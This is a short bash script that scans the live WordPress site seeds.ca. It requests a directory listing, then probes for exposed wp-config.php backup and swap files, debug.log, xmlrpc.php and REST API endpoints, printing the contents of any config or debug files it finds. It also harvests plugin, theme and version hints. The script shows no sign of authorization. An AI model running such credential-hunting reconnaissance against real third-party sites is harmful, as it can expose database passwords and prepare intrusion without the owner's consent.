#!/bin/bash
exec > out.log 2>&1
set -x
B=https://seeds.ca
echo "=== seedsx dir ==="
curl -sS -m 15 "$B/seedsx/" | head -c 800; echo
curl -sS -m 15 "$B/seedsx/" | grep -oiE '<title>[^<]*|Index of[^<]*' | head -3
echo "=== WP checks ==="
for u in wp-json/ wp-login.php readme.html wp-config.php.bak wp-config.php~ wp-config.bak wp-config.php.save .wp-config.php.swp wp-content/debug.log xmlrpc.php wp-sitemap.xml robots.txt; do
  code=$(curl -sS -m 15 -o /tmp/w -w '%{http_code}' "$B/$u"); sz=$(wc -c </tmp/w)
  echo "### $u -> $code len=$sz"
  case "$u" in *debug*|*config*) head -c 400 /tmp/w; echo;; esac
done
echo "=== version/plugin hints ==="
curl -sS -m 15 "$B/" | grep -oiE 'wp-content/(themes|plugins)/[a-z0-9._-]+|ver=[0-9.]+' | sort -u | head -30
echo "=== wp-json namespaces ==="
curl -sS -m 15 "$B/wp-json/" | head -c 600; echo
echo DONE
